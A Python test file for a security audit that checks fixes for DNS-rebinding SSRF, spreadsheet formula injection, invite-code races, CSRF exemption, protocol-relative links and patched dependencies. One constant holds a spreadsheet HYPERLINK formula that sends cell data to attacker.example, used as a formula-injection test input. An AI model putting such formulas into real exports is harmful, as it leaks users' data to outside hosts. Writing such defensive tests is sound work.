"""Pre-launch security audit (2 Dec 2026, branch security-audit). One test group per fixed finding; see
/workspace/review/security-audit/REPORT.md for severity and detail. All local: temp data dir, no network, nothing sent.

- S-01: every plain page read (browser_service._get, showwork.fetch_page, footage_import._http) connects through pin_proxy with no
  environment proxies, so the address that was checked is the address dialled (no DNS rebinding to loopback / metadata).
- S-02: generated .xlsx files never turn text into a live formula; generated .csv cells that a spreadsheet would run are neutralised.
- S-03: a one-time team join code and a one-time invite code are claimed atomically, so two racing sign-ups can't both use one.
- S-04: the follow-up system's webhook SETTING route is not CSRF-exempt.
- S-05: the chat markdown renderer never makes a protocol-relative (//host) link.
- S-06: requirements.lock carries the patched Pillow / certifi / filelock / opentelemetry-api."""
import io, re, threading, uuid, zipfile
from pathlib import Path
import pytest

ROOT = Path(__file__).resolve().parents[1]


# ------------------------------------------------------------------ S-01
class _Seen(Exception):
    pass


def test_s01_browser_service_get_is_pinned_and_ignores_env_proxies(monkeypatch):
    import httpx
    from operator_ai import browser_service as BS, pin_proxy
    got = {}
    class FakeClient:
        def __init__(self, *a, **k): got.update(k); raise _Seen()
    monkeypatch.setattr(httpx, "Client", FakeClient)
    monkeypatch.setattr(BS, "guard_url", lambda u, resolve=True: __import__("urllib.parse").parse.urlsplit(u))
    monkeypatch.setattr(BS, "_pace", lambda h: None)
    with pytest.raises(BS.BrowseError):
        BS._get("https://example.com/page", check_robots=False)
    assert got.get("proxy") == pin_proxy.url() and got.get("trust_env") is False and got.get("follow_redirects") is False


def test_s01_rebinding_answer_is_refused_by_the_pin_not_fetched(monkeypatch):
    """guard_url said public (first lookup); the pin's own lookup says loopback. Nothing local is reached and no page comes back."""
    import http.server
    from operator_ai import browser_service as BS, workspace
    hits = []
    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            hits.append(self.path); self.send_response(200); self.end_headers(); self.wfile.write(b"secret local page")
        def log_message(self, *a): pass
    srv = http.server.HTTPServer(("127.0.0.1", 0), H); th = threading.Thread(target=srv.serve_forever, daemon=True); th.start()
    try:
        monkeypatch.setattr(BS, "guard_url", lambda u, resolve=True: __import__("urllib.parse").parse.urlsplit(u))
        monkeypatch.setattr(BS, "_pace", lambda h: None)
        def pinned(url, *a, **k): raise ValueError("rebind.example resolves to a non-public address (127.0.0.1)")
        monkeypatch.setattr(workspace, "check_pinned", pinned)
        from operator_ai import egress_dns
        monkeypatch.setattr(egress_dns, "tunnel_mode", lambda: False)
        try:
            r = BS._get("http://rebind.example/admin", check_robots=False, timeout=5)
            assert r["status"] == 403 and "secret local page" not in r["text"]
        except BS.BrowseError:
            pass
        assert hits == []
    finally:
        srv.shutdown()


def test_s01_showwork_and_footage_reads_are_pinned(monkeypatch):
    import httpx, requests
    from operator_ai import showwork, footage_import, pin_proxy
    got = {}
    def fake_get(url, **k): got["showwork"] = k; raise _Seen()
    monkeypatch.setattr(httpx, "get", fake_get)
    monkeypatch.setattr(showwork, "_public", lambda h: True)
    assert showwork.fetch_page("https://example.com/") is None
    assert got["showwork"].get("proxy") == pin_proxy.url() and got["showwork"].get("trust_env") is False
    seen = {}
    def fake_rget(url, **k): seen.update(k); raise _Seen()
    monkeypatch.setattr(requests, "get", fake_rget)
    monkeypatch.setattr(footage_import, "_safe", lambda u: None)
    with pytest.raises(_Seen):
        footage_import._http("https://example.com/video.mp4")
    assert seen["proxies"] == {"http": pin_proxy.url(), "https": pin_proxy.url()} and seen["allow_redirects"] is False


def test_s01_env_no_proxy_cannot_bypass_the_explicit_pin(monkeypatch):
    """requests keeps an explicit proxies dict even when NO_PROXY / HTTPS_PROXY in the environment say otherwise."""
    import requests
    from requests.utils import resolve_proxies
    monkeypatch.setenv("NO_PROXY", "*"); monkeypatch.setenv("HTTPS_PROXY", "http://other.example:3128")
    req = requests.Request("GET", "https://example.com/v.mp4").prepare()
    assert resolve_proxies(req, {"http": "http://127.0.0.1:1", "https": "http://127.0.0.1:1"}, True)["https"] == "http://127.0.0.1:1"


# ------------------------------------------------------------------ S-02
EVIL = '=HYPERLINK("https://attacker.example/?d="&A1,"Click")'


def _sheet_xml(data):
    z = zipfile.ZipFile(io.BytesIO(data))
    return "".join(z.read(n).decode("utf-8") for n in z.namelist() if n.startswith("xl/worksheets/sheet"))


def test_s02_system_builder_xlsx_keeps_text_as_text_and_totals_as_formulas():
    from operator_ai import system_builder as SB
    spec = {"sheets": [{"name": "Leads [bad]: name?", "columns": ["Name", "Amount"], "rows": [[EVIL, 10], ["@cmd", 5]], "totals": ["Amount"]}], "notes": ["=1+1"]}
    data = SB.xlsx_bytes(spec); x = _sheet_xml(data)
    assert x.count("<f>") == 1 and "SUM(B2:B" in x          # only the app's own totals formula is a formula
    assert "HYPERLINK" in zipfile.ZipFile(io.BytesIO(data)).read("xl/sharedStrings.xml").decode()   # the text is kept, as a plain string
    c = SB.csv_bytes(spec["sheets"][0]).decode()
    assert "'=HYPERLINK" in c and "'@cmd" in c and "\n=" not in c


def test_s02_office_export_xlsx_has_no_formulas():
    from operator_ai import office
    x = _sheet_xml(office._xlsx([("Pipeline", ["Name"], [[EVIL], ["+SUM(1)"]])]))
    assert "<f>" not in x


# ------------------------------------------------------------------ S-03
@pytest.fixture(scope="module")
def app():
    from operator_ai import db
    prev = db.DEMO_DB
    db.DEMO_DB = Path(db.DB).with_name("demo_secaudit.db")
    from operator_ai.app import app as A
    from fastapi.testclient import TestClient
    boot = TestClient(A); boot.__enter__()
    yield A
    db.DEMO_DB = prev


PW = "sec-audit-password-1"


def _signup(app, invite):
    from fastapi.testclient import TestClient
    c = TestClient(app); c.__enter__()
    r = c.post("/api/signup", json={"invite": invite, "display": "Sec", "username": f"sec-{uuid.uuid4().hex[:8]}@example.com", "password": PW, "accept_terms": True})
    return c, r


def test_s03_one_time_invite_cannot_be_used_twice_even_on_a_stale_read(app, monkeypatch):
    from operator_ai import buyer, tenancy
    buyer._RL.clear()
    code = buyer.new_invite("sec-audit", 7, "test")
    c1, r1 = _signup(app, code)
    assert r1.status_code == 200, r1.text
    stale = {"code_hash": buyer._h(code), "note": "", "created": 0, "expires": 9e12, "used_at": None, "used_tid": None, "by": "test"}
    real = tenancy.reg_exec
    def racing(sql, args=(), one=False, write=False):   # the second racer read the row before the first one wrote it
        if sql.startswith("SELECT * FROM invites WHERE code_hash=?"): return dict(stale)
        return real(sql, args, one=one, write=write)
    monkeypatch.setattr(tenancy, "reg_exec", racing)
    c2, r2 = _signup(app, code)
    assert r2.status_code == 403, r2.text
    buyer._RL.clear()


def test_s03_one_time_join_code_cannot_be_used_twice_even_on_a_stale_read(app, monkeypatch):
    from fastapi.testclient import TestClient
    from operator_ai import buyer, csrf_guard, db
    buyer._RL.clear()
    owner, r = _signup(app, buyer.new_invite("sec-audit-owner", 7, "test"))
    assert r.status_code == 200, r.text
    csrf_guard.arm_client(owner)
    inv = owner.post("/api/tenant/team/invite", json={"role": "coach", "display": "Coach"})
    assert inv.status_code == 200, inv.text
    code = inv.json()["code"]
    def join(name):
        c = TestClient(app); c.__enter__()
        return c.post("/api/join", json={"code": code, "username": name, "display": "Coach", "password": PW, "accept_terms": True})
    a = join(f"coach-{uuid.uuid4().hex[:6]}@example.com")
    assert a.status_code == 200, a.text
    real_q = db.q
    def stale(sql, args=(), one=False):
        r = real_q(sql, args, one=one)
        if "FROM team_invites WHERE code_hash=?" in sql and one and r: r = {**r, "used_at": None, "used_by": None}
        return r
    monkeypatch.setattr(db, "q", stale)
    second = f"coach-{uuid.uuid4().hex[:6]}@example.com"
    b = join(second)
    assert b.status_code == 403, b.text
    monkeypatch.setattr(db, "q", real_q)
    from operator_ai import tenancy
    assert tenancy.login_tenant(second) is None          # no second account was made
    buyer._RL.clear()


# ------------------------------------------------------------------ S-04
def test_s04_followup_webhook_setting_route_is_csrf_guarded():
    from operator_ai import csrf_guard as C
    assert not C.EXEMPT.match("/api/growth/followup/abc123/webhook")
    assert C.EXEMPT.match("/api/billing/stripe/webhook") and C.EXEMPT.match("/api/webhooks/vslfunnel/x/calendly")


# ------------------------------------------------------------------ S-05
def test_s05_chat_markdown_links_are_never_protocol_relative():
    src = (ROOT / "web/src/components/agent.tsx").read_text(encoding="utf-8")
    assert r"\((?:#\/|\/(?![\/\\])|https:\/\/)" in src


# ------------------------------------------------------------------ S-06
def test_s06_lockfile_has_the_patched_versions():
    lock = dict(l.strip().split("==", 1) for l in (ROOT / "requirements.lock").read_text().splitlines() if "==" in l)
    v = lambda s: tuple(int(x) for x in re.findall(r"\d+", s))
    assert v(lock["pillow"]) >= (13, 0, 0) and v(lock["certifi"]) >= (2026, 10, 18)
    assert v(lock["filelock"]) >= (4, 2, 1) and v(lock["opentelemetry-api"]) >= (1, 45, 2)
